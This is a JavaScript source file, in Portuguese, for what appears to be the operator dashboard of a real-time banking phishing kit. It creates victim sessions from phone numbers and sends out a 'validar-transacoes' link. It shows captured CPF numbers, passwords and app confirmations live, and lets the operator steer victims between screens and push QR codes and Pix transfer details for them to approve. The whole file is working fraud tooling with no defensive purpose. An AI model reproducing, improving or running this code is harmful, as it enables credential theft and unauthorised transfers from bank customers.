var chave = sessionStorage.getItem('adm') || '';
function bindBotoes(){ var e=$('entrarBtn'); if(e) e.addEventListener('click', entrar); var s=$('sairBtn'); if(s) s.addEventListener('click', sair); var cr=$('criarBtn'); if(cr) cr.addEventListener('click', criarSessao); }
var atual = null, timerLista = null, timerFeed = null;
var qrs = {}, dadosAtuais = {};

var CAMPOS = [
  { id: 'cpf', t: 'CPF', f: 'informou o CPF', alt: ['cpf'] },
  { id: 'senha', t: 'Senha', f: 'digitou a senha', alt: ['senha'] },
  { id: 'escolha1', t: 'Escolha 1', f: 'escolheu na transação 1', alt: ['escolha1'] },
  { id: 'confirmado1', t: 'Confirmou 1', f: 'confirmou no app (transação 1)', alt: ['confirmado1'] },
  { id: 'escolha2', t: 'Escolha 2', f: 'escolheu na transação 2', alt: ['escolha2'] },
  { id: 'confirmado2', t: 'Confirmou 2', f: 'confirmou no app (transação 2)', alt: ['confirmado2'] }
];

var FICHA = [
  { id: 'valor2', t: 'Valor (2)', ph: 'R$ 0,00' },
  { id: 'fav2', t: 'Nome (2)', ph: 'Nome do favorecido' },
  { id: 'cpf2', t: 'CPF (2)', ph: '000.000.000-00' },
  { id: 'inst2', t: 'Instituição (2)', ph: 'Banco' },
  { id: 'chave2', t: 'Chave (2)', ph: 'Chave pix' },
  { id: 'tipo2', t: 'Tipo (2)', ph: 'AGENDADA' },
  { id: 'data2', t: 'Data (2)', ph: 'dd/mm' }
];

var NOMES = { 1:'Login', 2:'Varredura 1', 3:'Transação 1', 4:'Varredura 2', 5:'Transação 2', 6:'Encerramento' };
var ALVO_QR = { 1: 2, 2: 4 };
var TELA_SLOT = { 1: 3, 2: 5 };

function cab() { return { 'x-admin-key': chave, 'Content-Type': 'application/json' }; }
function $(id) { return document.getElementById(id); }

function cardDoCampo(campo) {
  for (var i = 0; i < CAMPOS.length; i++) if (CAMPOS[i].alt.indexOf(campo) >= 0) return CAMPOS[i];
  return null;
}

function hora(iso) {
  if (!iso) return '--:--';
  var d = new Date(iso);
  return String(d.getHours()).padStart(2,'0') + ':' + String(d.getMinutes()).padStart(2,'0') + ':' + String(d.getSeconds()).padStart(2,'0');
}

function mostrarLogin() {
  $('login').style.display = 'flex';
  $('painel').style.display = 'none';
  $('painel').classList.add('esconde');
}

function entrar() {
  chave = $('senha').value.trim();
  if (!chave) { $('erro').textContent = 'Informe a chave'; return; }
  $('erro').textContent = 'Verificando...';
  fetch('/api/sessions', { headers: cab() }).then(function (r) {
    if (r.status === 401) { $('erro').textContent = 'Chave incorreta'; return; }
    if (!r.ok) { $('erro').textContent = 'Falha ' + r.status + ' na API'; return; }
    sessionStorage.setItem('adm', chave);
    $('erro').textContent = '';
    abrirPainel();
  }).catch(function () { $('erro').textContent = 'Falha de conexão'; });
}

function abrirPainel() {
  $('login').style.display = 'none';
  var p = $('painel');
  p.classList.remove('esconde');
  p.style.display = 'flex';
  p.style.flexDirection = 'column';
  p.style.height = '100vh';
  lista();
  clearInterval(timerLista);
  timerLista = setInterval(lista, 2000);
}

function sair() {
  sessionStorage.removeItem('adm');
  chave = '';
  clearInterval(timerLista);
  clearInterval(timerFeed);
  atual = null;
  $('senha').value = '';
  mostrarLogin();
}

function criarSessao() {
  var tel = ($('novoTel').value || '').replace(/\D/g, '');
  if (tel.length < 10) { alert('Telefone inválido'); return; }
  var link = $('novoLink');
  fetch('/api/kick', { method: 'POST', headers: cab(), body: JSON.stringify({ telefone_b: tel }) })
    .then(function (r) { return r.json().catch(function () { return {}; }); })
    .then(function (j) {
      if (j && j.ok && j.sid) {
        $('novoTel').value = '';
        link.style.display = 'block';
        link.textContent = location.origin + '/validar-transacoes?s=' + j.sid;
        if (j.envio && j.envio.erro) alert('Sessão criada, mas envio falhou: ' + j.envio.erro);
        else if (j.envio && j.envio.manual) alert('Sessão criada. Envio manual (SendPulse off).');
        selecionar(j.sid);
        $('lista').dataset.sig = '';
        lista();
      } else {
        alert((j && j.erro) || 'Falha ao criar');
      }
    }).catch(function () { alert('Falha de conexão'); });
}

function lista() {
  fetch('/api/sessions', { headers: cab() }).then(function (r) {
    if (r.status === 401) { sair(); return null; }
    return r.json();
  }).then(function (j) {
    if (!j) return;
    var box = $('lista');
    $('cont').textContent = j.length + (j.length === 1 ? ' sessão' : ' sessões');
    if (!j.length) { box.innerHTML = '<div class="vazio">Aguardando sessões...</div>'; box.dataset.sig = ''; return; }
    var sig = JSON.stringify(j.map(function (s) { return [s.id, s.tela, s.atualizado_em]; }));
    if (box.dataset.sig === sig) return;
    box.dataset.sig = sig;
    box.innerHTML = '';
    j.forEach(function (s) {
      var vivo = s.atualizado_em && (Date.now() - new Date(s.atualizado_em).getTime() < 30000);
      var d = document.createElement('div');
      d.className = 'sess' + (s.id === atual ? ' on' : '');
      d.innerHTML = '<div class="l1"><span class="dot' + (vivo ? ' on' : '') + '"></span>'
        + '<span class="et">T' + s.tela + '</span>'
        + '<span class="hr">' + hora(s.atualizado_em) + '</span></div>'
        + '<div class="ip">' + s.id + '</div>';
      d.onclick = function () { selecionar(s.id); };
      box.appendChild(d);
    });
  }).catch(function () {});
}

function selecionar(id) {
  atual = id;
  dadosAtuais = {};
  var lado = $('lado');
  lado.innerHTML = '<div class="vazio">Carregando...</div>';
  lado.dataset.pronto = '';
  clearInterval(timerFeed);
  detalhe();
  timerFeed = setInterval(detalhe, 1500);
}

function detalhe() {
  if (!atual) return;
  fetch('/api/live?sid=' + encodeURIComponent(atual), { cache: 'no-store' }).then(function (r) {
    if (!r.ok) throw 0;
    return r.json();
  }).then(function (j) {
    var lado = $('lado');
    if (!lado.dataset.pronto) { montarBase(); lado.dataset.pronto = '1'; }
    dadosAtuais = j.dados || {};
    $('dSid').textContent = atual;
    $('dEt').textContent = 'T' + j.tela;
    $('dHora').textContent = 'link: ' + location.origin + '/validar-transacoes?s=' + atual;
    var sel = $('selEtapa');
    if (sel) sel.value = String(j.tela);
    pintarCards(dadosAtuais);
    pintarQrRemoto(1, j.qr1 || null);
    pintarQrRemoto(2, j.qr2 || null);
    pintarLogs(j.eventos || []);
  }).catch(function () {
    var lado = $('lado');
    if (!lado.dataset.pronto) {
      lado.innerHTML = '<div class="vazio">Sessão não encontrada ou API fora.</div>';
    } else {
      var h = $('dHora');
      if (h) h.textContent = 'sem resposta da API — tentando de novo';
    }
  });
}

function montarBase() {
  $('lado').innerHTML =
    '<div class="scab"><div class="l1"><span class="ip" id="dSid">—</span><span class="et" id="dEt">T—</span>'
    + '<div class="acoes"><button onclick="copiarTudo()">Copiar tudo</button>'
    + '<button onclick="apagar()">Apagar</button></div></div>'
    + '<div class="m" id="dHora"></div></div>'
    + '<div class="sec"><h2>Dados capturados</h2><span class="linha"></span></div>'
    + '<div class="cards" id="cards"></div>'
    + '<div class="sec"><h2>Ficha da transferência 2 (espelho)</h2><span class="linha"></span></div>'
    + '<div class="cards" id="ficha"></div>'
    + '<div class="sec"><h2>Qr de confirmação (upload de png)</h2><span class="linha"></span></div>'
    + '<div class="qrs">' + qrHtml(1, 'Qr 1') + qrHtml(2, 'Qr 2') + '</div>'
    + '<div class="sec"><h2>Registro</h2><span class="linha"></span></div>'
    + '<div class="logs" id="logs"><div class="vazio">Nada registrado ainda.</div></div>'
    + '<div class="manual" id="manual">'
    + '<div class="sec" style="padding:18px 0 10px"><h2>Controle manual</h2><span class="linha"></span>'
    + '<button onclick="alternarManual()">Assumir orquestração</button></div>'
    + '<div class="cx">'
    + '<select id="selEtapa">' + Object.keys(NOMES).map(function (n) { return '<option value="' + n + '">' + n + ' — ' + NOMES[n] + '</option>'; }).join('') + '</select>'
    + '<button onclick="irPara()">Ir para tela</button>'
    + '<button onclick="forcar(1)">Reiniciar</button>'
    + '<button class="per" onclick="forcar(6)">Finalizar</button>'
    + '<div class="dica">O cliente é levado na hora para a tela escolhida. As varreduras só concluem depois que o QR do slot é enviado.</div>'
    + '</div></div>';
  preencherFichaInputs();
}

function qrHtml(n, titulo) {
  var form = '';
  if (n === 2) {
    form = '<div class="ficha-form">'
      + FICHA.map(function (c) {
          var full = c.id === 'data2' ? ' class="full"' : '';
          return '<div' + full + '><label for="in_' + c.id + '">' + c.t + '</label>'
            + '<input id="in_' + c.id + '" placeholder="' + (c.ph || '') + '" data-ficha="' + c.id + '"></div>';
        }).join('')
      + '</div>';
  }
  return '<div class="qr"><div class="t">' + titulo + ' <span>· tela ' + ALVO_QR[n] + '</span></div>'
    + '<label class="cx" id="cx' + n + '"><input type="file" accept="image/*" onchange="escolherQR(' + n + ', this)"><span class="ph">clique para<br>escolher a imagem</span></label>'
    + form
    + '<div class="bt"><button class="pri" id="env' + n + '" disabled onclick="enviarQR(' + n + ')">Enviar</button>'
    + (n === 2 ? '<button onclick="salvarFicha()">Salvar ficha</button>' : '')
    + '<button onclick="limparQR(' + n + ')">Limpar</button></div></div>';
}

function preencherFichaInputs() {
  FICHA.forEach(function (c) {
    var el = $('in_' + c.id);
    if (el && dadosAtuais[c.id]) el.value = dadosAtuais[c.id];
  });
}

function reduzir(file, cb) {
  var img = new Image();
  var url = URL.createObjectURL(file);
  img.onload = function () {
    var max = 900, w = img.width, h = img.height;
    if (w > h && w > max) { h = Math.round(h * max / w); w = max; }
    else if (h >= w && h > max) { w = Math.round(w * max / h); h = max; }
    var c = document.createElement('canvas');
    c.width = w; c.height = h;
    c.getContext('2d').drawImage(img, 0, 0, w, h);
    URL.revokeObjectURL(url);
    cb(c.toDataURL('image/png'));
  };
  img.onerror = function () { URL.revokeObjectURL(url); cb(null); };
  img.src = url;
}

function escolherQR(n, input) {
  var f = input.files[0];
  if (!f) return;
  reduzir(f, function (b64) {
    if (!b64) { alert('Não foi possível ler a imagem'); return; }
    qrs[n] = b64;
    $('cx' + n).innerHTML = '<img src="' + b64 + '"><input type="file" accept="image/*" onchange="escolherQR(' + n + ', this)">';
    $('env' + n).disabled = false;
  });
}

function comando(corpo) {
  return fetch('/api/commands', { method: 'POST', headers: cab(), body: JSON.stringify(corpo) })
    .then(function (r) { return r.json().catch(function () { return {}; }); })
    .then(function (j) { if (j && j.ok === false) alert(j.erro || 'comando recusado'); return j; })
    .catch(function () { alert('Falha ao enviar o comando'); });
}

function fichaDosInputs() {
  var f = {};
  FICHA.forEach(function (c) {
    var el = $('in_' + c.id);
    if (el && el.value.trim()) f[c.id] = el.value.trim();
  });
  return f;
}

function enviarQR(n) {
  if (!atual) return;
  if (n === 2 && !qrs[2]) {
    // QR 2 ja esta no servidor (pintado remotamente): so a ficha
    // precisa ir. Nunca sobrescreve o QR com vazio.
    salvarFicha();
    return;
  }
  if (!qrs[n]) return;
  if (n === 2) {
    var f = fichaDosInputs();
    if (!f.valor2 || !f.fav2 || !f.cpf2 || !f.chave2) {
      if (!confirm('Ficha incompleta (valor, nome, cpf, chave). Enviar assim mesmo?')) return;
    }
  }
  $('env' + n).disabled = true;
  $('env' + n).textContent = 'Enviando...';
  var corpo = { sid: atual, acao: 'qr', slot: String(n), valor: qrs[n], tela: TELA_SLOT[n] };
  if (n === 2) corpo.dados = fichaDosInputs();
  comando(corpo).then(function (j) {
    $('env' + n).textContent = 'Enviar';
    $('env' + n).disabled = false;
    if (j && j.ok) detalhe();
  });
}

function salvarFicha() {
  if (!atual) return;
  var f = fichaDosInputs();
  if (!Object.keys(f).length) { alert('Preencha ao menos um campo da ficha'); return; }
  comando({ sid: atual, acao: 'ficha', dados: f }).then(function (j) {
    if (j && j.ok) { alert('Ficha salva. A tela 5 atualiza sozinha.'); detalhe(); }
  });
}

function limparQR(n) {
  if (!atual) return;
  qrs[n] = null;
  $('env' + n).disabled = true;
  $('cx' + n).innerHTML = '<input type="file" accept="image/*" onchange="escolherQR(' + n + ', this)"><span class="ph">clique para<br>escolher a imagem</span>';
  comando({ sid: atual, acao: 'limpar', slot: String(n) }).then(function () { detalhe(); });
}

function forcar(n) { if (atual) comando({ sid: atual, acao: 'ir', tela: n }).then(function () { detalhe(); }); }
function irPara() { var n = Number($('selEtapa').value); if (n) forcar(n); }
function alternarManual() { $('manual').classList.toggle('aberto'); }

function pintarCards(dados) {
  var box = $('cards');
  if (!box) return;
  if (!box.dataset.pronto) {
    box.innerHTML = CAMPOS.map(function (c) {
      return '<div class="card" id="cd_' + c.id + '"><div class="cab"><span class="t">' + c.t + '</span></div>'
        + '<div class="corpo"><span class="val" id="vl_' + c.id + '"><span class="nada">aguardando</span></span>'
        + '<button class="cp" onclick="copiarCampo(\'' + c.id + '\')">copiar</button></div></div>';
    }).join('');
    box.dataset.pronto = '1';
  }
  CAMPOS.forEach(function (c) {
    var el = $('vl_' + c.id), card = $('cd_' + c.id);
    if (!el) return;
    var v = dados[c.id];
    if (v) {
      if (el.dataset.v !== v) { el.dataset.v = v; el.textContent = v; }
      card.classList.add('on');
    } else {
      el.dataset.v = '';
      el.innerHTML = '<span class="nada">aguardando</span>';
      card.classList.remove('on');
    }
  });
  pintarFicha(dados);
}

function pintarFicha(dados) {
  var box = $('ficha');
  if (!box) return;
  if (!box.dataset.pronto) {
    box.innerHTML = FICHA.map(function (c) {
      return '<div class="card ficha" id="fc_' + c.id + '"><div class="cab"><span class="t">' + c.t + '</span></div>'
        + '<div class="corpo"><span class="val" id="fv_' + c.id + '"><span class="nada">aguardando</span></span></div></div>';
    }).join('');
    box.dataset.pronto = '1';
  }
  var inputsJaTem = !!document.activeElement && document.activeElement.dataset && document.activeElement.dataset.ficha;
  FICHA.forEach(function (c) {
    var el = $('fv_' + c.id), card = $('fc_' + c.id);
    if (!el) return;
    var v = dados[c.id];
    if (v) {
      if (el.dataset.v !== v) { el.dataset.v = v; el.textContent = v; }
      card.classList.add('on');
    } else {
      el.dataset.v = '';
      el.innerHTML = '<span class="nada">aguardando</span>';
      card.classList.remove('on');
    }
    var inp = $('in_' + c.id);
    if (inp && !inputsJaTem && v && !inp.value) inp.value = v;
  });
}

function pintarQrRemoto(n, valor) {
  var cx = $('cx' + n);
  if (!cx) return;
  if (!valor) {
    // Servidor zerou o slot: limpa a previa remota na hora, mas nao
    // apaga uma imagem local ainda nao enviada (ela nao tem dataset.src).
    if (cx.dataset.src) {
      delete cx.dataset.src;
      cx.innerHTML = '<input type="file" accept="image/*" onchange="escolherQR(' + n + ', this)"><span class="ph">clique para<br>escolher a imagem</span>';
    }
    return;
  }
  if (cx.dataset.src === valor) return;
  cx.dataset.src = valor;
  qrs[n] = valor;
  var btnEnv = $('env' + n);
  if (btnEnv) { btnEnv.disabled = false; btnEnv.textContent = 'Enviar'; }
  cx.innerHTML = '<img src="' + valor + '"><input type="file" accept="image/*" onchange="escolherQR(' + n + ', this)">';
}

function copiarCampo(id) {
  var el = $('vl_' + id), v = el && el.dataset.v;
  if (!v) return;
  navigator.clipboard.writeText(v).then(function () {
    var b = document.querySelector('#cd_' + id + ' button.cp');
    b.textContent = 'copiado'; b.classList.add('ok');
    setTimeout(function () { b.textContent = 'copiar'; b.classList.remove('ok'); }, 1400);
  });
}

function copiarTudo() {
  if (!atual) return;
  fetch('/api/live?sid=' + encodeURIComponent(atual), { cache: 'no-store' })
    .then(function (r) { return r.json(); })
    .then(function (j) {
      var d = j.dados || {};
      var linhas = ['Sessão: ' + atual, ''];
      CAMPOS.forEach(function (c) { if (d[c.id]) linhas.push(c.t + ': ' + d[c.id]); });
      FICHA.forEach(function (c) { if (d[c.id]) linhas.push(c.t + ': ' + d[c.id]); });
      navigator.clipboard.writeText(linhas.join('\n'));
      var b = document.querySelector('.scab button');
      b.textContent = 'copiado'; setTimeout(function () { b.textContent = 'copiar tudo'; }, 1400);
    });
}

function frase(e) {
  var campo = e.campo || '', valor = e.valor || '';
  if (e.acao === 'ir') return { t: 'operador levou para a tela ' + valor, tela: 1, kind: 'tela', ic: '▸', tag: 'Tela' };
  if (e.acao === 'qr') return { t: 'operador enviou o ' + (campo || 'qr'), kind: 'qr', ic: '▦', tag: 'QR' };
  if (e.acao === 'limpar') return { t: 'operador limpou o ' + (campo || 'qr'), kind: 'qr', ic: '▦', tag: 'QR' };
  if (e.acao === 'reset') return { t: 'operador reiniciou a sessão', kind: 'qr', ic: '↺', tag: 'QR' };
  if (e.acao === 'ficha') return { t: 'operador salvou a ficha (' + campo + ')', v: valor, kind: 'qr', ic: '✎', tag: 'Ficha' };
  var c = cardDoCampo(campo);
  if (c) return { t: c.f, v: valor, kind: 'cliente', ic: c.id === 'cpf' ? '◈' : (c.id === 'senha' ? '●' : '✓'), tag: 'Cliente' };
  if (campo === 'sessao') return { t: 'abriu a página', kind: 'cliente', ic: '○', tag: 'Cliente' };
  if (campo === 'etapa') return { t: 'seguiu para a tela ' + valor, tela: 1, kind: 'tela', ic: '▸', tag: 'Tela' };
  return { t: campo, v: valor, kind: 'cliente', ic: '✓', tag: 'Cliente' };
}

function pintarLogs(eventos) {
  var box = $('logs');
  if (!box) return;
  if (!eventos.length) { box.innerHTML = '<div class="vazio">Nada registrado ainda.</div>'; return; }
  var cab = '<div class="logs-cab"><span class="pulse"></span><span class="tt">Registro ao vivo</span><span class="cnt">' + eventos.length + ' evento' + (eventos.length === 1 ? '' : 's') + '</span></div>';
  var anteriores = parseInt(box.dataset.n || '0', 10);
  box.innerHTML = cab;
  eventos.forEach(function (e, i) {
    var f = frase(e);
    var d = document.createElement('div');
    d.className = 'log ' + (f.kind || 'cliente') + (i >= anteriores ? ' novo' : '');
    d.innerHTML = '<span class="ic">' + (f.ic || '✓') + '</span>'
      + '<span class="h">' + hora(e.criado_em) + '</span>'
      + '<span class="tx">' + f.t + (f.v ? ' <b>' + f.v + '</b>' : '') + '</span>'
      + '<span class="tag">' + (f.tag || 'Cliente') + '</span>';
    box.appendChild(d);
  });
  box.dataset.n = String(eventos.length);
  box.scrollTop = box.scrollHeight;
}

function apagar() {
  if (!atual) return;
  if (!confirm('Apagar esta sessão?')) return;
  fetch('/api/sessions?sid=' + atual, { method: 'DELETE', headers: cab() }).then(function () {
    atual = null;
    clearInterval(timerFeed);
    $('lado').innerHTML = '<div class="vazio">Selecione uma sessão na lista.</div>';
    $('lado').dataset.pronto = '';
    $('lista').dataset.sig = '';
    lista();
  });
}

$('senha').addEventListener('keydown', function (e) { if (e.key === 'Enter') entrar(); });
bindBotoes();
$('novoTel').addEventListener('keydown', function (e) { if (e.key === 'Enter') criarSessao(); });

if (chave) abrirPainel(); else mostrarLogin();
